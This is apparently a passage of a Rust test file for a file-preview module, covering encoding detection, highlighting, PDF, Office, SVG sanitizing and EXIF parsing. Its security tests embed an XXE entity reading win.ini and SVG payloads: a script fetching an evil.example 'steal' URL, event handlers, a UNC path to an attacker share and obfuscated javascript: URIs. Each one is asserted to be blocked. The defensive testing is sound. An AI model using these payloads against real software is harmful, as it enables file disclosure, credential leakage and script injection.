//! Comprehensive tests for NanoFiles Module 4 Quick Look multi-format preview decoders:
//! - `QL-P1-01`: Encoding detection (UTF-8/UTF-16/GB18030/Shift-JIS), chunked large-file reading,
//!   lexical syntax highlighting, and pure-Rust Markdown block parsing
//! - `QL-P1-02`: Native Windows WinRT PDF page rasterization + bounded cross-tab LRU cache
//! - `QL-P1-03`: Pure-Rust OpenXML Office preview (`.docx`, `.xlsx`, `.pptx`) + DTD/XXE blocking
//! - `QL-P1-04`: Safe SVG sanitization (XSS/SSRF/DTD blocking), EXIF parser, RAW/PSD/CR3 embedded
//!   JPEG extraction
//! - `QL-P2-03`: 64 KiB Hex + ASCII preview & zero-disk-write archive entry multi-format Quick Look

use std::fs;
use std::io::{Cursor, ErrorKind, Write};
use std::os::windows::ffi::OsStrExt;
use std::path::{Path, PathBuf};

use windows::Win32::Storage::FileSystem::{
    FILE_ATTRIBUTE_NORMAL, FILE_ATTRIBUTE_OFFLINE, SetFileAttributesW,
};
use windows::core::PCWSTR;
use zip::ZipWriter;
use zip::write::SimpleFileOptions;

use shell_files::preview::{
    MAX_HEX_PREVIEW_BYTES, MAX_SVG_BYTES, PdfPageCache, PdfPageCacheKey, decode_utf8_safe_prefix,
    detect_and_decode_text, extract_raw_or_design_preview_bytes, format_hex_bytes,
    highlight_code_lines, load_and_sanitize_svg, load_and_sanitize_svg_bytes, load_hex_preview,
    load_office_preview, load_preview, load_preview_with_options, load_raw_or_design_preview,
    load_text_chunk, parse_exif_meta_from_bytes, parse_exif_meta_from_path, parse_markdown_blocks,
    parse_office_preview_from_bytes, preview_entry_bytes, preview_entry_bytes_with_options,
    probe_image_dimensions_bytes, render_pdf_first_page_from_bytes, render_pdf_page_cached,
    render_pdf_page_from_bytes,
};
use shell_files::{
    CodeTokenKind, MarkdownBlock, OfficeDocPreview, PdfPagePreview, PreviewContent,
};

struct TempDir(PathBuf);

impl TempDir {
    fn new(tag: &str) -> Self {
        let dir = std::env::temp_dir().join(format!(
            "nanofiles-ql-{}-{tag}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap_or_default()
                .as_nanos()
        ));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("create temp dir");
        Self(dir)
    }

    fn path(&self) -> &Path {
        &self.0
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

fn build_zip_bytes(parts: &[(&str, &[u8])]) -> Vec<u8> {
    let mut cursor = Cursor::new(Vec::new());
    {
        let mut writer = ZipWriter::new(&mut cursor);
        let opts = SimpleFileOptions::default();
        for (name, content) in parts {
            writer.start_file(*name, opts).expect("start zip entry");
            writer.write_all(content).expect("write zip entry");
        }
        writer.finish().expect("finish zip");
    }
    cursor.into_inner()
}

/// Builds a minimal valid multi-page PDF document with exact byte xref offsets.
fn build_minimal_pdf(page_count: usize) -> Vec<u8> {
    let mut pdf = Vec::new();
    pdf.extend_from_slice(b"%PDF-1.4\n");
    let mut offsets = Vec::new();

    // Obj 1: Catalog
    offsets.push(pdf.len());
    pdf.extend_from_slice(b"1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n");

    // Obj 2: Pages
    let kids: String = (0..page_count)
        .map(|i| format!("{} 0 R", 3 + i))
        .collect::<Vec<_>>()
        .join(" ");
    offsets.push(pdf.len());
    pdf.extend_from_slice(
        format!("2 0 obj\n<< /Type /Pages /Kids [ {kids} ] /Count {page_count} >>\nendobj\n")
            .as_bytes(),
    );

    // Obj 3..: Individual Page objects (612x792 US Letter)
    for i in 0..page_count {
        offsets.push(pdf.len());
        pdf.extend_from_slice(
            format!(
                "{} 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>\nendobj\n",
                3 + i
            )
            .as_bytes(),
        );
    }

    let xref_pos = pdf.len();
    pdf.extend_from_slice(format!("xref\n0 {}\n", offsets.len() + 1).as_bytes());
    pdf.extend_from_slice(b"0000000000 65535 f \n");
    for off in &offsets {
        pdf.extend_from_slice(format!("{off:010} 00000 n \n").as_bytes());
    }
    pdf.extend_from_slice(
        format!(
            "trailer\n<< /Size {} /Root 1 0 R >>\nstartxref\n{xref_pos}\n%%EOF\n",
            offsets.len() + 1
        )
        .as_bytes(),
    );
    pdf
}

/// Builds a minimal valid JPEG containing SOF0 dimensions and EOI.
fn build_minimal_jpeg(width: u16, height: u16) -> Vec<u8> {
    let mut jpg = vec![0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10];
    jpg.extend_from_slice(b"JFIF\0\x01\x01\x00\x00\x01\x00\x01\x00\x00");
    jpg.extend_from_slice(&[0xFF, 0xC0, 0x00, 0x0B, 8]);
    jpg.extend_from_slice(&height.to_be_bytes());
    jpg.extend_from_slice(&width.to_be_bytes());
    jpg.extend_from_slice(&[3, 1, 0x11, 0]);
    jpg.extend_from_slice(&[0xFF, 0xDA, 0x00, 0x08, 1, 1, 0, 0, 63, 0, 0x12, 0x34, 0xFF, 0xD9]);
    jpg
}

/// Builds a synthetic little-endian TIFF/EXIF block with Make, Model, Orientation, DateTimeOriginal,
/// ExposureTime, FNumber, ISO, FocalLength, LensModel, and optional embedded JPEG tags.
fn build_synthetic_tiff_exif(embedded_jpeg: Option<&[u8]>) -> Vec<u8> {
    let mut tiff = Vec::new();
    tiff.extend_from_slice(b"II");
    tiff.extend_from_slice(&42u16.to_le_bytes());
    tiff.extend_from_slice(&8u32.to_le_bytes());

    let ifd0_count: u16 = if embedded_jpeg.is_some() { 6 } else { 4 };
    let ifd0_size = 2 + usize::from(ifd0_count) * 12 + 4;
    let exif_ifd_off = 8 + ifd0_size;
    let exif_count: u16 = 6;
    let exif_size = 2 + usize::from(exif_count) * 12 + 4;
    let mut data_off = exif_ifd_off + exif_size;

    let mut extra_data = Vec::new();
    let mut alloc_bytes = |b: &[u8]| -> u32 {
        let off = data_off as u32;
        extra_data.extend_from_slice(b);
        data_off += b.len();
        off
    };

    let make_off = alloc_bytes(b"Canon\0");
    let model_off = alloc_bytes(b"EOS R5\0");
    let dt_off = alloc_bytes(b"2025:05:10 14:30:00\0");
    let lens_off = alloc_bytes(b"RF 50mm F1.2L\0");

    let mut rat = Vec::new();
    rat.extend_from_slice(&1u32.to_le_bytes());
    rat.extend_from_slice(&250u32.to_le_bytes());
    let exp_off = alloc_bytes(&rat);

    let mut fnum = Vec::new();
    fnum.extend_from_slice(&28u32.to_le_bytes());
    fnum.extend_from_slice(&10u32.to_le_bytes());
    let fnum_off = alloc_bytes(&fnum);

    let mut focal = Vec::new();
    focal.extend_from_slice(&50u32.to_le_bytes());
    focal.extend_from_slice(&1u32.to_le_bytes());
    let focal_off = alloc_bytes(&focal);

    let jpeg_meta = embedded_jpeg.map(|j| (alloc_bytes(j), j.len() as u32));

    let push_entry = |dst: &mut Vec<u8>, tag: u16, typ: u16, count: u32, val: u32| {
        dst.extend_from_slice(&tag.to_le_bytes());
        dst.extend_from_slice(&typ.to_le_bytes());
        dst.extend_from_slice(&count.to_le_bytes());
        dst.extend_from_slice(&val.to_le_bytes());
    };

    // IFD0
    tiff.extend_from_slice(&ifd0_count.to_le_bytes());
    push_entry(&mut tiff, 0x010F, 2, 6, make_off);
    push_entry(&mut tiff, 0x0110, 2, 7, model_off);
    push_entry(&mut tiff, 0x0112, 3, 1, 6); // Orientation = Rotate 90 CW
    if let Some((j_off, j_len)) = jpeg_meta {
        push_entry(&mut tiff, 0x0201, 4, 1, j_off);
        push_entry(&mut tiff, 0x0202, 4, 1, j_len);
    }
    push_entry(&mut tiff, 0x8769, 4, 1, exif_ifd_off as u32);
    tiff.extend_from_slice(&0u32.to_le_bytes());

    // ExifIFD
    assert_eq!(tiff.len(), exif_ifd_off);
    tiff.extend_from_slice(&exif_count.to_le_bytes());
    push_entry(&mut tiff, 0x829A, 5, 1, exp_off);
    push_entry(&mut tiff, 0x829D, 5, 1, fnum_off);
    push_entry(&mut tiff, 0x8827, 3, 1, 400);
    push_entry(&mut tiff, 0x9003, 2, 20, dt_off);
    push_entry(&mut tiff, 0x920A, 5, 1, focal_off);
    push_entry(&mut tiff, 0xA434, 2, 14, lens_off);
    tiff.extend_from_slice(&0u32.to_le_bytes());

    tiff.extend_from_slice(&extra_data);
    tiff
}

#[test]
fn encoding_detection_utf8_utf16_gbk_shift_jis_and_chunked_streaming() {
    let tmp = TempDir::new("text-chunk");

    // 1. UTF-8 BOM, UTF-16 LE, UTF-16 BE
    let mut utf8_bom = vec![0xEF, 0xBB, 0xBF];
    utf8_bom.extend_from_slice("你好 NanoDock".as_bytes());
    let (decoded, enc) = detect_and_decode_text(&utf8_bom);
    assert_eq!(enc, "UTF-8 BOM");
    assert_eq!(decoded, "你好 NanoDock");

    let mut utf16_le = vec![0xFF, 0xFE];
    for u in "Line1\n你好\nLine3".encode_utf16() {
        utf16_le.extend_from_slice(&u.to_le_bytes());
    }
    let (decoded_le, enc_le) = detect_and_decode_text(&utf16_le);
    assert_eq!(enc_le, "UTF-16 LE");
    assert_eq!(decoded_le, "Line1\n你好\nLine3");

    let mut utf16_be = vec![0xFE, 0xFF];
    for u in "BE-文本".encode_utf16() {
        utf16_be.extend_from_slice(&u.to_be_bytes());
    }
    let (decoded_be, enc_be) = detect_and_decode_text(&utf16_be);
    assert_eq!(enc_be, "UTF-16 BE");
    assert_eq!(decoded_be, "BE-文本");

    // 2. GBK ("中文文档预览") vs Shift-JIS ("こんにちは世界")
    let (gbk_bytes, _, _) = encoding_rs::GB18030.encode("中文文档预览测试内容");
    let (gbk_text, gbk_label) = detect_and_decode_text(&gbk_bytes);
    assert_eq!(gbk_label, "GB18030");
    assert_eq!(gbk_text, "中文文档预览测试内容");

    let (sjis_bytes, _, _) = encoding_rs::SHIFT_JIS.encode("こんにちは、ナノドックの世界です");
    let (sjis_text, sjis_label) = detect_and_decode_text(&sjis_bytes);
    assert_eq!(sjis_label, "Shift-JIS");
    assert_eq!(sjis_text, "こんにちは、ナノドックの世界です");

    // 3. Truncated UTF-8 safe prefix drops incomplete trailing multibyte sequence cleanly.
    let raw_utf8 = "hello你好".as_bytes();
    let cut = &raw_utf8[..raw_utf8.len() - 1];
    assert_eq!(decode_utf8_safe_prefix(cut, true), "hello你");

    // 4. Chunked streaming loader on a 3,000-line file without loading entire file into RAM.
    let big_log = tmp.path().join("server.log");
    let mut log_body = String::new();
    for i in 1..=3_000 {
        log_body.push_str(&format!("2026-12-29 [INFO] entry={i} payload=abcdef0123456789\n"));
    }
    fs::write(&big_log, &log_body).unwrap();

    let (first_chunk, has_more_1, total_bytes) = load_text_chunk(&big_log, 0, 50).unwrap();
    assert_eq!(total_bytes, log_body.len() as u64);
    assert!(has_more_1);
    assert_eq!(first_chunk.len(), 50);
    assert_eq!(first_chunk[0].line_number, 1);
    assert_eq!(first_chunk[49].line_number, 50);
    assert!(first_chunk[0].text.contains("entry=1 "));

    let (tail_chunk, has_more_2, _) = load_text_chunk(&big_log, 2_985, 50).unwrap();
    assert!(!has_more_2);
    assert_eq!(tail_chunk.len(), 15);
    assert_eq!(tail_chunk[0].line_number, 2_986);
    assert_eq!(tail_chunk[14].line_number, 3_000);

    // 5. UTF-16 LE chunked reading.
    let utf16_file = tmp.path().join("wide.txt");
    fs::write(&utf16_file, &utf16_le).unwrap();
    let (u16_lines, u16_more, _) = load_text_chunk(&utf16_file, 1, 1).unwrap();
    assert!(u16_more);
    assert_eq!(u16_lines.len(), 1);
    assert_eq!(u16_lines[0].line_number, 2);
    assert_eq!(u16_lines[0].text, "你好");
}

#[test]
fn lexical_code_highlighter_and_markdown_block_parser() {
    let rust_src = "\
// 顶部注释
/* block
   comment */
pub fn compute(val: u32, name: String) -> Option<usize> {
    let msg = \"hello \\\"世界\\\"\";
    println!(\"{msg} {}\", 0xFF);
    Some(val as usize)
}";
    let highlighted = highlight_code_lines(rust_src, "rust", 10);
    assert_eq!(highlighted.len(), 8);
    assert_eq!(highlighted[0].line_number, 11);

    // Verify all spans lie on valid UTF-8 boundaries.
    for line in &highlighted {
        for span in &line.spans {
            assert!(span.start < span.end && span.end <= line.text.len());
            assert!(line.text.is_char_boundary(span.start));
            assert!(line.text.is_char_boundary(span.end));
        }
    }
    assert!(highlighted[0].spans.iter().any(|s| s.kind == CodeTokenKind::Comment));
    assert!(highlighted[1].spans.iter().any(|s| s.kind == CodeTokenKind::Comment));
    assert!(highlighted[2].spans.iter().any(|s| s.kind == CodeTokenKind::Comment));

    let fn_line = &highlighted[3];
    let has_token = |line: &shell_files::HighlightedLine, text: &str, kind: CodeTokenKind| {
        line.spans
            .iter()
            .any(|s| s.kind == kind && &line.text[s.start..s.end] == text)
    };
    assert!(has_token(fn_line, "pub", CodeTokenKind::Keyword));
    assert!(has_token(fn_line, "fn", CodeTokenKind::Keyword));
    assert!(has_token(fn_line, "compute", CodeTokenKind::Function));
    assert!(has_token(fn_line, "u32", CodeTokenKind::TypeName));
    assert!(has_token(fn_line, "String", CodeTokenKind::TypeName));
    assert!(has_token(fn_line, "Option", CodeTokenKind::TypeName));

    let macro_line = &highlighted[5];
    assert!(has_token(macro_line, "println!", CodeTokenKind::Macro));
    assert!(has_token(macro_line, "0xFF", CodeTokenKind::Number));
    assert!(highlighted[4].spans.iter().any(|s| s.kind == CodeTokenKind::String));

    // Python + JSON highlighting.
    let py = highlight_code_lines("# py comment\ndef greet(x):\n    return 'hi'", "python", 0);
    assert!(py[0].spans.iter().any(|s| s.kind == CodeTokenKind::Comment));
    assert!(has_token(&py[1], "def", CodeTokenKind::Keyword));
    assert!(has_token(&py[1], "greet", CodeTokenKind::Function));
    assert!(py[2].spans.iter().any(|s| s.kind == CodeTokenKind::String));

    let js = highlight_code_lines(r#"{"ok": true, "n": 42}"#, "json", 0);
    assert!(has_token(&js[0], "true", CodeTokenKind::Keyword));
    assert!(has_token(&js[0], "42", CodeTokenKind::Number));

    // Markdown parsing.
    let md = "\
# NanoFiles Quick Look

Intro paragraph line 1
continues on line 2.

---

> Quoted wisdom
> second line

- Bullet A
2. Ordered B

| Format | Engine |
| --- | :---: |
| PDF | WinRT |
| DOCX | Pure Rust |

```rust
let x = 1;
```

![Diagram](diagram.png)
";
    let blocks = parse_markdown_blocks(md);
    assert!(blocks.contains(&MarkdownBlock::Heading {
        level: 1,
        text: "NanoFiles Quick Look".to_string()
    }));
    assert!(blocks.contains(&MarkdownBlock::Paragraph(
        "Intro paragraph line 1 continues on line 2.".to_string()
    )));
    assert!(blocks.contains(&MarkdownBlock::HorizontalRule));
    assert!(blocks.contains(&MarkdownBlock::Quote("Quoted wisdom\nsecond line".to_string())));
    assert!(blocks.contains(&MarkdownBlock::ListItem {
        ordered: false,
        index: 0,
        text: "Bullet A".to_string()
    }));
    assert!(blocks.contains(&MarkdownBlock::ListItem {
        ordered: true,
        index: 2,
        text: "Ordered B".to_string()
    }));
    assert!(blocks.contains(&MarkdownBlock::Table {
        headers: vec!["Format".to_string(), "Engine".to_string()],
        rows: vec![
            vec!["PDF".to_string(), "WinRT".to_string()],
            vec!["DOCX".to_string(), "Pure Rust".to_string()],
        ],
    }));
    assert!(blocks.contains(&MarkdownBlock::CodeBlock {
        language: "rust".to_string(),
        code: "let x = 1;".to_string(),
    }));
    assert!(blocks.contains(&MarkdownBlock::Image {
        alt: "Diagram".to_string(),
        src: "diagram.png".to_string(),
    }));
}

#[test]
fn pdf_lru_cache_eviction_and_native_winrt_pdf_render() {
    // 1. Deterministic LRU cache eviction by page cap & byte cap.
    let mut cache = PdfPageCache::with_limits(2, 1024);
    let make_page = |idx: u32, byte_len: usize| PdfPagePreview {
        page_index: idx,
        total_pages: 5,
        width: 10,
        height: 10,
        rgba: vec![255u8; byte_len],
    };
    let k0 = PdfPageCacheKey::new("a.pdf".into(), 100, 0, 500);
    let k1 = PdfPageCacheKey::new("a.pdf".into(), 100, 1, 500);
    let k2 = PdfPageCacheKey::new("a.pdf".into(), 100, 2, 500);

    cache.insert(k0.clone(), make_page(0, 400));
    cache.insert(k1.clone(), make_page(1, 400));
    assert_eq!(cache.len(), 2);
    assert_eq!(cache.total_bytes(), 800);

    // Promote k0 so k1 becomes LRU.
    assert!(cache.lookup(&k0).is_some());
    cache.insert(k2.clone(), make_page(2, 400));
    assert_eq!(cache.len(), 2);
    assert!(cache.lookup(&k0).is_some());
    assert!(cache.lookup(&k1).is_none(), "LRU page k1 must be evicted");
    assert!(cache.lookup(&k2).is_some());

    // Byte-cap eviction: inserting 900 bytes evicts everything else to stay <= 1024.
    let k3 = PdfPageCacheKey::new("b.pdf".into(), 100, 0, 500);
    cache.insert(k3.clone(), make_page(0, 900));
    assert_eq!(cache.len(), 1);
    assert_eq!(cache.total_bytes(), 900);
    assert!(cache.lookup(&k3).is_some());

    // 2. Native WinRT PDF rendering from in-memory bytes and cached disk file.
    let pdf_bytes = build_minimal_pdf(2);
    let (total_pages, first) =
        render_pdf_first_page_from_bytes(&pdf_bytes, 320).expect("WinRT render first page");
    assert_eq!(total_pages, 2);
    let page0 = first.expect("page 0 bitmap");
    assert_eq!(page0.page_index, 0);
    assert!(page0.width >= 200 && page0.height > 0);
    assert_eq!(page0.rgba.len(), (page0.width * page0.height * 4) as usize);

    let page1 = render_pdf_page_from_bytes(&pdf_bytes, 1, 256).expect("WinRT render page 1");
    assert_eq!(page1.page_index, 1);
    assert_eq!(page1.total_pages, 2);
    assert_eq!(page1.rgba.len(), (page1.width * page1.height * 4) as usize);

    // Disk cached render + load_preview dispatch.
    let tmp = TempDir::new("pdf");
    let pdf_path = tmp.path().join("sample.pdf");
    fs::write(&pdf_path, &pdf_bytes).unwrap();
    let cached_1 = render_pdf_page_cached(&pdf_path, 0, 300).expect("cached render 1");
    let cached_2 = render_pdf_page_cached(&pdf_path, 0, 300).expect("cached render 2 hit");
    assert_eq!(cached_1, cached_2);

    let PreviewContent::Pdf {
        total_pages: preview_pages,
        first_page,
        ..
    } = load_preview(&pdf_path).expect("load_preview pdf")
    else {
        panic!("expected PreviewContent::Pdf");
    };
    assert_eq!(preview_pages, 2);
    assert!(first_page.is_some());
}

#[test]
fn pure_rust_office_docx_xlsx_pptx_and_dtd_blocking() {
    // 1. DOCX
    let docx_xml = br#"<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p><w:r><w:t>Quarterly Report</w:t></w:r></w:p>
    <w:p><w:r><w:t>Revenue grew 42%.</w:t></w:r></w:p>
    <w:tbl>
      <w:tr><w:tc><w:p><w:r><w:t>Region</w:t></w:r></w:p></w:tc><w:tc><w:p><w:r><w:t>Total</w:t></w:r></w:p></w:tc></w:tr>
      <w:tr><w:tc><w:p><w:r><w:t>APAC</w:t></w:r></w:p></w:tc><w:tc><w:p><w:r><w:t>1200</w:t></w:r></w:p></w:tc></w:tr>
    </w:tbl>
  </w:body>
</w:document>"#;
    let docx_bytes = build_zip_bytes(&[("word/document.xml", docx_xml)]);
    let OfficeDocPreview::Docx {
        paragraphs,
        tables,
        truncated,
    } = parse_office_preview_from_bytes("docx", &docx_bytes).expect("parse docx")
    else {
        panic!("expected Docx");
    };
    assert!(!truncated);
    assert_eq!(paragraphs, vec!["Quarterly Report", "Revenue grew 42%."]);
    assert_eq!(
        tables,
        vec![vec![
            vec!["Region".to_string(), "Total".to_string()],
            vec!["APAC".to_string(), "1200".to_string()],
        ]]
    );

    // 2. XLSX
    let wb_xml = br#"<?xml version="1.0"?>
<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <sheets><sheet name="Sales" sheetId="1" r:id="rId1"/></sheets>
</workbook>"#;
    let rels_xml = br#"<?xml version="1.0"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Target="worksheets/sheet1.xml"/>
</Relationships>"#;
    let sst_xml = br#"<?xml version="1.0"?>
<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <si><t>Product</t></si>
  <si><t>NanoDock</t></si>
</sst>"#;
    let sheet_xml = br#"<?xml version="1.0"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <sheetData>
    <row r="1"><c r="A1" t="s"><v>0</v></c><c r="B1" t="inlineStr"><is><t>Units</t></is></c></row>
    <row r="2"><c r="A2" t="s"><v>1</v></c><c r="B2"><v>999</v></c><c r="C2" t="b"><v>1</v></c></row>
  </sheetData>
</worksheet>"#;
    let xlsx_bytes = build_zip_bytes(&[
        ("xl/workbook.xml", wb_xml),
        ("xl/_rels/workbook.xml.rels", rels_xml),
        ("xl/sharedStrings.xml", sst_xml),
        ("xl/worksheets/sheet1.xml", sheet_xml),
    ]);
    let OfficeDocPreview::Xlsx { sheets, truncated } =
        parse_office_preview_from_bytes("xlsx", &xlsx_bytes).expect("parse xlsx")
    else {
        panic!("expected Xlsx");
    };
    assert!(!truncated);
    assert_eq!(sheets.len(), 1);
    assert_eq!(sheets[0].name, "Sales");
    assert_eq!(sheets[0].total_rows, 2);
    assert_eq!(sheets[0].rows[0], vec!["Product", "Units"]);
    assert_eq!(sheets[0].rows[1], vec!["NanoDock", "999", "TRUE"]);

    // 3. PPTX (inserted out of order to test slide numeric sort)
    let slide2 = br#"<?xml version="1.0"?>
<p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">
  <p:cSld><p:spTree>
    <p:sp><p:nvSpPr><p:nvPr><p:ph type="title"/></p:nvPr></p:nvSpPr><p:txBody><a:p><a:r><a:t>Architecture</a:t></a:r></a:p></p:txBody></p:sp>
    <p:sp><p:txBody><a:p><a:r><a:t>Zero disk writes</a:t></a:r></a:p></p:txBody></p:sp>
  </p:spTree></p:cSld>
</p:sld>"#;
    let slide1 = br#"<?xml version="1.0"?>
<p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">
  <p:cSld><p:spTree>
    <p:sp><p:nvSpPr><p:nvPr><p:ph type="ctrTitle"/></p:nvPr></p:nvSpPr><p:txBody><a:p><a:r><a:t>Welcome</a:t></a:r></a:p></p:txBody></p:sp>
  </p:spTree></p:cSld>
</p:sld>"#;
    let pptx_bytes = build_zip_bytes(&[
        ("ppt/slides/slide2.xml", slide2),
        ("ppt/slides/slide1.xml", slide1),
    ]);
    let OfficeDocPreview::Pptx {
        slides,
        total_slides,
    } = parse_office_preview_from_bytes("pptx", &pptx_bytes).expect("parse pptx")
    else {
        panic!("expected Pptx");
    };
    assert_eq!(total_slides, 2);
    assert_eq!(slides[0].index, 1);
    assert_eq!(slides[0].title, "Welcome");
    assert_eq!(slides[1].index, 2);
    assert_eq!(slides[1].title, "Architecture");
    assert_eq!(slides[1].lines, vec!["Zero disk writes"]);

    // 4. DTD/XXE payload must be rejected cleanly.
    let xxe_xml = br#"<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">]><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>&xxe;</w:t></w:r></w:p></w:body></w:document>"#;
    let xxe_docx = build_zip_bytes(&[("word/document.xml", xxe_xml)]);
    assert!(parse_office_preview_from_bytes("docx", &xxe_docx).is_err());
}

#[test]
fn svg_sanitizer_blocks_xss_ssrf_and_dtd_while_preserving_vectors() {
    let malicious_svg = br##"<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 240 120" onload="alert(1)">
  <defs><linearGradient id="g1"><stop offset="0%" stop-color="#fff"/></linearGradient></defs>
  <script>fetch("https://evil.example/steal")</script>
  <foreignObject><div>evil</div></foreignObject>
  <rect x="0" y="0" width="100" height="50" fill="url(#g1)" onclick="pwn()" style="background:url(https://evil.example/bg.png)"/>
  <image href="https://evil.example/pixel.png" xlink:href="file:///C:/secret.png" width="10" height="10"/>
  <use href="#g1"/>
  <a href="\\attacker\share\ntlm"><circle cx="10" cy="10" r="5"/></a>
</svg>"##;

    let clean = load_and_sanitize_svg_bytes(malicious_svg).expect("sanitize svg");
    assert_eq!((clean.width, clean.height), (240, 120));
    assert!(!clean.sanitized_svg.contains("<script"));
    assert!(!clean.sanitized_svg.contains("foreignObject"));
    assert!(!clean.sanitized_svg.contains("onload"));
    assert!(!clean.sanitized_svg.contains("onclick"));
    assert!(!clean.sanitized_svg.contains("https://evil.example"));
    assert!(!clean.sanitized_svg.contains("file:///"));
    assert!(!clean.sanitized_svg.contains("\\\\attacker"));
    assert!(clean.sanitized_svg.contains("<rect"));
    assert!(clean.sanitized_svg.contains("href=\"#g1\""));

    // DTD rejected.
    let dtd_svg = b"<!DOCTYPE svg [<!ENTITY x \"boom\">]><svg><rect/></svg>";
    assert!(load_and_sanitize_svg_bytes(dtd_svg).is_err());

    // Oversized > 4 MiB rejected.
    let huge = vec![b' '; MAX_SVG_BYTES + 16];
    assert!(load_and_sanitize_svg_bytes(&huge).is_err());

    // A3-H3 SSRF hardening: strip <style>/<animate>/<set>/<animateTransform>/<foreignObject>,
    // strip control chars/whitespace before URL validation, and reject non-fragment `url(...)`
    // across all presentation attributes while keeping local `url(#id)`.
    let ssrf_svg = br##"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100">
  <defs><linearGradient id="ok_grad"><stop offset="0%" stop-color="#000"/></linearGradient></defs>
  <style>@import url(https://evil.example/a.css); rect { fill: url(http://evil.example/b.svg#x); }</style>
  <animate attributeName="href" to="https://evil.example/anim.svg"/>
  <set attributeName="href" to="file:///C:/secret.txt"/>
  <animateTransform attributeName="transform" type="rotate" from="0" to="360"/>
  <foreignObject><iframe>evil</iframe></foreignObject>
  <rect x="0" y="0" width="10" height="10"
        fill="url(#ok_grad)"
        stroke="url(https://evil.example/stroke.svg#s)"
        filter="url( &#x09; http://evil.example/f.svg#f )"
        clip-path="url('//attacker/share/c.svg#c')"
        mask="url(file:///C:/m.svg#m)"
        marker-end="url(ftp://evil.example/mk.svg#m)"
        cursor="url(https://evil.example/cur.png), auto"/>
  <image href=" &#x09; h&#x0a;ttps://evil.example/obf.png" width="5" height="5"/>
  <a href=" &#x09; java&#x0a;script:alert(1)"><circle cx="5" cy="5" r="2"/></a>
</svg>"##;
    let hardened = load_and_sanitize_svg_bytes(ssrf_svg).expect("sanitize ssrf svg");
    for forbidden in [
        "<style",
        "<animate",
        "<set",
        "animateTransform",
        "foreignObject",
        "evil.example",
        "attacker",
        "file:///",
        "javascript:",
        "stroke=",
        "filter=",
        "clip-path=",
        "mask=",
        "marker-end=",
        "cursor=",
    ] {
        assert!(
            !hardened.sanitized_svg.contains(forbidden),
            "sanitized SVG must strip `{forbidden}`: {}",
            hardened.sanitized_svg
        );
    }
    assert!(hardened.sanitized_svg.contains("fill=\"url(#ok_grad)\""));
}

#[test]
fn large_txt_and_log_route_to_streamable_highlighted_text_while_small_txt_stays_text() {
    let tmp = TempDir::new("stream-log-txt");
    let small_txt = tmp.path().join("small.txt");
    fs::write(&small_txt, "hello small text\n").unwrap();
    assert!(matches!(
        load_preview(&small_txt).unwrap(),
        PreviewContent::Text { truncated: false, .. }
    ));

    let log_path = tmp.path().join("app.log");
    let big_body = "2026-12-29 [INFO] streaming log line payload 0123456789abcdef\n".repeat(2_000);
    fs::write(&log_path, &big_body).unwrap();
    assert!(matches!(
        load_preview(&log_path).unwrap(),
        PreviewContent::HighlightedText { has_more: true, .. }
    ));

    let big_txt = tmp.path().join("big.txt");
    fs::write(&big_txt, &big_body).unwrap();
    assert!(matches!(
        load_preview(&big_txt).unwrap(),
        PreviewContent::HighlightedText { has_more: true, .. }
    ));
}

#[test]
fn exif_parser_and_raw_psd_cr3_embedded_jpeg_extraction() {
    // 1. JPEG with APP1 EXIF + SOF0 dimensions.
    let tiff_exif = build_synthetic_tiff_exif(None);
    let mut app1 = Vec::new();
    app1.extend_from_slice(b"Exif\0\0");
    app1.extend_from_slice(&tiff_exif);
    let mut jpeg_with_exif = vec![0xFF, 0xD8, 0xFF, 0xE1];
    jpeg_with_exif.extend_from_slice(&((app1.len() + 2) as u16).to_be_bytes());
    jpeg_with_exif.extend_from_slice(&app1);
    jpeg_with_exif.extend_from_slice(&build_minimal_jpeg(1920, 1080)[2..]);

    let exif = parse_exif_meta_from_bytes(&jpeg_with_exif).expect("parse JPEG EXIF");
    assert_eq!((exif.width, exif.height), (1920, 1080));
    assert_eq!(exif.orientation, 6);
    assert_eq!(exif.camera_make.as_deref(), Some("Canon"));
    assert_eq!(exif.camera_model.as_deref(), Some("EOS R5"));
    assert_eq!(exif.exposure_time.as_deref(), Some("1/250s"));
    assert_eq!(exif.f_number.as_deref(), Some("f/2.8"));
    assert_eq!(exif.iso, Some(400));
    assert_eq!(exif.focal_length.as_deref(), Some("50mm"));
    assert_eq!(exif.lens.as_deref(), Some("RF 50mm F1.2L"));
    assert!(exif.date_taken_unix_secs.is_some());

    // 2. WebP VP8X dimension probe.
    let mut webp = b"RIFF\x18\0\0\0WEBPVP8X\x0A\0\0\0\0\0\0\0".to_vec();
    let w_minus_1: u32 = 800 - 1;
    let h_minus_1: u32 = 600 - 1;
    webp.extend_from_slice(&[
        (w_minus_1 & 0xFF) as u8,
        ((w_minus_1 >> 8) & 0xFF) as u8,
        ((w_minus_1 >> 16) & 0xFF) as u8,
        (h_minus_1 & 0xFF) as u8,
        ((h_minus_1 >> 8) & 0xFF) as u8,
        ((h_minus_1 >> 16) & 0xFF) as u8,
    ]);
